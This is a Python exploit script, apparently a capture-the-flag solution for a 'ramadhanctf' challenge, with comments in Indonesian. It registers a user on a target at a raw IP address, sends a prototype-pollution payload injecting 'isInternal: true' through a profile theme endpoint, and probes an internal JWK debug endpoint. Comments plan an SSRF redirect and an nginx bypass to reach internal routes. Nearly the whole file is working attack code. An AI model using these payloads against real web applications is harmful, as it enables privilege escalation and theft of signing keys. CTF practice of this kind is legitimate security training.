import requests
import json
import jwt as pyjwt
from cryptography.hazmat.primitives import serialization
from cryptography.hazmat.primitives.asymmetric import rsa
from cryptography.hazmat.backends import default_backend
import time

TARGET = "http://178.128.24.96:126"
UNAME = f"pwner{int(time.time())}"
PASS = "Pwn3rPass!"

# ── Step 1: Register & Login ─────────────────────────────────────────────
print("[1] Register...")
r = requests.post(f"{TARGET}/api/register", json={"username": UNAME, "password": PASS})
print(r.text)

print("[1] Login...")
r = requests.post(f"{TARGET}/api/login", json={"username": UNAME, "password": PASS})
token = r.json()["token"]
print(f"[+] Token: {token[:50]}...")
headers = {"Authorization": f"Bearer {token}"}

# ── Step 2: Prototype Pollution → inject isInternal:true ─────────────────
print("\n[2] Prototype Pollution → isInternal: true ...")
r = requests.patch(f"{TARGET}/api/profile/theme",
    headers=headers,
    json={"theme": {"__proto__": {"isInternal": True}}}
)
print(f"[+] {r.status_code} {r.text}")

# ── Step 3: Submit report → worker fetch /internal/debug/jwk ─────────────
# Tapi assertAllowed() butuh URL mulai dengan http://notes.ramadhanctf.local
# Gunakan redirect trick: notes.ramadhanctf.local → redirect ke http://app:3000/internal/...
# Alternatif: langsung akses /internal/debug/jwk dari luar via nginx bypass

# Cek dulu apakah /internal bisa diakses langsung
print("\n[3] Coba akses /internal/debug/jwk langsung...")
r = requests.get(f"{TARGET}/internal/debug/jwk", params={"token": token})
print(f"Status: {r.status_code}")
print(r.text[:200])
